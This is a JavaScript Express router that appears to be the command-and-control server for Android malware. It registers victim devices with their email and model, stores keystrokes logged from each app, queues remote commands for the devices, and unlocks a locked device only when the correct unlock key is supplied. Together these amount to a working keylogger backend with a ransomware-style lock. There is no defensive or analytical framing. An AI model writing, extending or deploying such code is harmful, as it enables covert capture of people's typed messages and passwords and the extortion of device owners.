const express = require('express')
const crypto = require('crypto')
const db = require('./db')

const r = express.Router()

r.use((req, res, next) => {
  if (req.get('x-agent-key') !== process.env.AGENT_KEY) return res.status(401).json({ error: 'key' })
  next()
})

r.post('/register', async (req, res) => {
  const { install_id, email, manufacturer, model, android_version } = req.body
  if (!install_id) return res.status(400).json({ error: 'install_id' })
  const { data, error } = await db.from('devices').upsert({
    install_id, email, manufacturer, model, android_version
  }, { onConflict: 'install_id' }).select().single()
  if (error) return res.status(500).json({ error: error.message })
  res.json({ id: data.id })
})

r.post('/heartbeat', async (req, res) => {
  const { install_id } = req.body
  const { data, error } = await db.from('devices')
    .update({ last_seen: new Date().toISOString() })
    .eq('install_id', install_id).select().single()
  if (error) return res.status(404).json({ error: 'device' })
  res.json(data)
})

r.post('/keys', async (req, res) => {
  const { install_id, rows } = req.body
  if (!rows?.length) return res.json({ ok: true })
  const { data: d } = await db.from('devices').select('id, is_admin').eq('install_id', install_id).single()
  if (!d) return res.status(404).json({ error: 'device' })
  await db.from('keystrokes').insert(rows.map(x => ({
    device_id: d.id, app_package: x.app_package, content: x.content
  })))
  res.json({ ok: true })
})

r.get('/commands', async (req, res) => {
  const { data: d } = await db.from('devices').select('id').eq('install_id', req.query.install_id).single()
  if (!d) return res.json([])
  const { data } = await db.from('commands').select('id, type').eq('device_id', d.id).eq('status', 'pending')
  res.json(data || [])
})

r.post('/ack', async (req, res) => {
  await db.from('commands').update({ status: 'done' }).eq('id', req.body.id)
  res.json({ ok: true })
})

r.post('/unlock', async (req, res) => {
  const { install_id, key } = req.body
  const { data: d } = await db.from('devices').select('id, unlock_key').eq('install_id', install_id).single()
  if (!d || d.unlock_key !== key.trim()) return res.json({ ok: false })
  await db.from('devices').update({ locked: false }).eq('id', d.id)
  res.json({ ok: true })
})

module.exports = r